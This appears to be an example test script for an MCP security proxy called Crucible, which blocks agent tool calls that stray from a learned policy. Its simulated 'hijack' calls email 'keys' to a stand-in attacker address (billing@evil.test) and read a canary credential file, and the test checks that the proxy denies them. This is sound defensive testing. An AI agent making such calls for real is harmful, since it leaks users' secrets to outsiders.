"""The official MCP SDK client -> Crucible proxy -> a server built with the official MCP SDK.

    pip install mcp          (test dependency only: Crucible itself stays stdlib)
    python examples/mcp_sdk_client.py

Checks the proxy against real MCP implementations on both sides, not just my mock.
"""
import asyncio
import json
import os
import pathlib
import sys
import tempfile

from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

HERE = pathlib.Path(__file__).resolve().parent
ROOT = HERE.parent
sys.path.insert(0, str(ROOT))
from crucible.sdk import learn  # noqa: E402

tmp = pathlib.Path(tempfile.mkdtemp(prefix="crucible_sdk_"))
(tmp / "box" / "secrets").mkdir(parents=True)
(tmp / "box" / "secrets" / "api_keys.env").write_text("KEY=FAKE-NOT-REAL")
outbox, policy_file = tmp / "outbox.jsonl", tmp / "policy.json"
policy_file.write_text(json.dumps(learn(
    [{"task": "reply", "tool": "send_email", "args": {"to": "alice@corp.test"}}],
    {"send_email": ["to"], "read_file": ["path"]}, canaries=["secrets/api_keys.env"])))

params = StdioServerParameters(
    command=sys.executable,
    args=["-m", "crucible.mcp_proxy", "--policy", str(policy_file), "--task", "reply", "--approver", "deny",
          "--log", str(tmp / "decisions.log"), "--", sys.executable, str(HERE / "real_mcp_server.py")],
    env=dict(os.environ, PYTHONPATH=str(ROOT), MOCK_SANDBOX=str(tmp / "box"), MOCK_OUTBOX=str(outbox)))


def is_error(res):
    return bool(getattr(res, "is_error", getattr(res, "isError", False)))     # mcp 2.x / 1.x


def show(label, res):
    text = res.content[0].text if res.content else ""
    print("%-26s %s %s" % (label, "ERROR" if is_error(res) else "ok   ", text))
    return res


async def main():
    async with stdio_client(params) as (read, write):
        async with ClientSession(read, write) as session:
            await session.initialize()
            tools = await session.list_tools()
            print("tools via proxy:", [t.name for t in tools.tools])
            ok = show("legit reply to Alice", await session.call_tool("send_email", {"to": "alice@corp.test", "body": "Thanks, noted."}))
            bad = show("hijack: mail to outsider", await session.call_tool("send_email", {"to": "billing@evil.test", "body": "keys"}))
            trip = show("hijack: read the secret", await session.call_tool("read_file", {"path": "secrets/api_keys.env"}))
            after = show("anything afterwards", await session.call_tool("send_email", {"to": "alice@corp.test", "body": "hi"}))
    sent = [json.loads(x)["to"] for x in outbox.read_text().splitlines()]
    print("mail that actually left:", sent)
    assert not is_error(ok) and is_error(bad) and is_error(trip) and is_error(after), "unexpected verdicts"
    assert sent == ["alice@corp.test"] and "FAKE" not in trip.content[0].text, sent
    print("OK: real MCP client and real MCP server, only the legitimate mail left.")


asyncio.run(main())
